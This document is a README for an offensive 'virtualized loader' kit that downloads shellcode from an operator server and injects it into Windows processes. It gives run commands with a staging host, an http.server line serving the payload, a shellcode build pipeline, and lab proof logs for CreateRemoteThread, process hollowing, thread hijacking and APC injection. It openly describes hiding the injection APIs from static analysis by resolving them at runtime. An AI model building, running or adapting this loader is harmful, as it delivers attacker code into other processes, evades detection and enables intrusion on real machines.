# load — virtualized loader (HTTP staging + remote-process injection)

Demo kit of the "virtualized loader": the whole loader logic (HTTP GET +
the injection chains) lives in the BYTECODE and shared libs, not in the
runner. The runner binary has no import-table entry for any injection API
(see the proof section) - the APIs are resolved at runtime by the VM FFI.
A static analyst sees a socket loop and `GetProcAddress`-style imports,
not a loader. Swapping technique = shipping a new `.bc`; the runner never
changes.

## Modules (sources in `win/`; shared libs: `job` `http` `https` `inject`)

| module              | method                    | what it does |
|----------------------|---------------------------|--------------|
| `load.inject_http`   | `inject.remote_thread`    | classic CreateRemoteThread into an existing pid |
| `load.inject_hollow` | `inject.spawn`            | CreateProcessW(SUSPENDED) + write + RIP redirect + resume - the "process hollowing" shape (minus the image unmap: nothing to unmap for a raw payload); the spawned process IS the demo (popup in an interactive session, marker always) |
| `load.inject_hijack` | `inject.thread_hijack`    | suspend an existing thread, rewrite RIP, resume - no CreateRemoteThread call at all; the payload REPLACES the thread's work |
| `load.inject_apc`    | `inject.apc_queue`        | QueueUserAPC onto a thread - fires on its next ALERTABLE wait (pick the thread accordingly; a GUI message loop usually never goes alertable) |
| `load.inject_https`  | `inject.remote_thread`    | same as inject_http but staged over TLS: `https.get(url)` rides the runner's HTTP backend (WinHTTP), self-signed lab certs accepted |

Every module: ~15 lines of code - `job.ready("windows", "FFI NET")` (the
whole prologue: platform guard, POLY flags, required args, usage line),
`http.get(...)` (or `https.get(url)` for TLS staging), ONE explicit
`inject.*` call, report + `___JSON___` line (`method` field says which
technique ran).

```console
cube> runbc ops.ps notepad                       # pick the target pid
cube> runbc load.inject_http host=198.51.100.5 port=8000 path=/sc.bin pid=3668
cube> runbc load.inject_hollow host=198.51.100.5 exe=notepad.exe
cube> runbc load.inject_hijack host=198.51.100.5 pid=4532   # tid auto-picked
cube> runbc load.inject_apc host=198.51.100.5 pid=<pid of a poll/service loop>
cube> runbc load.inject_https url=https://198.51.100.5:8444/sc.bin pid=5128
```

Serve the shellcode from the operator box:

    cd modules/load && python3 -m http.server 8000    # serves sc.bin

## Payload kit

| file                  | role |
|-----------------------|------|
| `vload_msgbox.c`      | PIC x64 shellcode: PEB walk -> kernel32 -> export parse -> `CreateFileA`/`WriteFile` marker (`C:\Windows\Temp\vload_pwned.txt`) + `LoadLibraryA(user32)` -> `MessageBoxA`. No CRT, no imports, stack strings only |
| `build_shellcode.sh`  | mingw build + `.text` extraction + E9 trampoline (see the math comment: rel32 = section offset of `entry`, NOT offset-5) |
| `sc.bin` (built)      | 965 bytes, entry at offset 0 |

Payload contract for ALL methods: position independent, entry at offset
0, no thread arguments; a MessageBox in session 0 stays invisible - the
marker file is the proof on headless hosts.

## Proof executed (Ludus SRV01, 2026-11-28, agent session 3)

0. `inject_https` -> notepad 5128 (session 0): TLS GET (self-signed
   python https server :8444) -> HTTP 200, 965 bytes injected; marker read
   back over WinRM: `vload: shellcode executed` (staging log: `GET /sc.bin`
   from 10.5.10.11).
1. `inject_http` -> notepad 1988 (2026-11-27) (session 0): fetch 200, OpenProcess,
   VirtualAllocEx, WriteProcessMemory, CreateRemoteThread OK; marker read
   back over WinRM: `vload: shellcode executed`.
2. `inject_hollow` -> spawned notepad 4532 suspended, payload written,
   context redirected, resumed: marker written again, process alive
   (thread parked in the invisible popup).
3. `inject_hijack` -> thread 752 of 4532: suspend, context read (Rip at
   the modal-wait address), RIP rewritten to the payload, resume OK.
4. Operator http.server log: `GET /sc.bin` from 10.5.10.11 for each run.
5. Local end-to-end under wine: `inject_http` + `inject_hollow` both
   create the marker in the wineprefix. Note (wine only): hijacking a
   thread parked in a message wait does not redirect until the wait
   returns - on real Windows (SRV01 above) it does. APC mechanics queue
   fine everywhere; the fire depends on the target thread hitting an
   alertable wait.

## Why "virtualized"

Import table of the runner (`objdump -p cuber.exe`): ADVAPI32, KERNEL32
(CloseHandle, CreateProcessA, file ops, GetModuleHandleA...), CRT,
WINHTTP, WS2_32 - **no** OpenProcess, VirtualAllocEx,
WriteProcessMemory, CreateRemoteThread, QueueUserAPC, GetThreadContext:
the whole loader API surface is resolved at runtime by the VM FFI.

## Notes / limits

- fetch is plain HTTP/1.0 close-delimited (no chunked; 2 MB cap); TLS
  staging is `https.get(url)` (runner HTTP_REQUEST hostcall, self-signed
  certs accepted in lab);
- `inject.thread_hijack` loses the original RIP: the thread never resumes
  its work (fine for a sacrificial/hollowed process, think twice for a
  business-critical thread);
- APC is queued, not forced: it fires only when the thread goes
  alertable - aim at poll loops, service workers, sockets with
  overlapped completions.
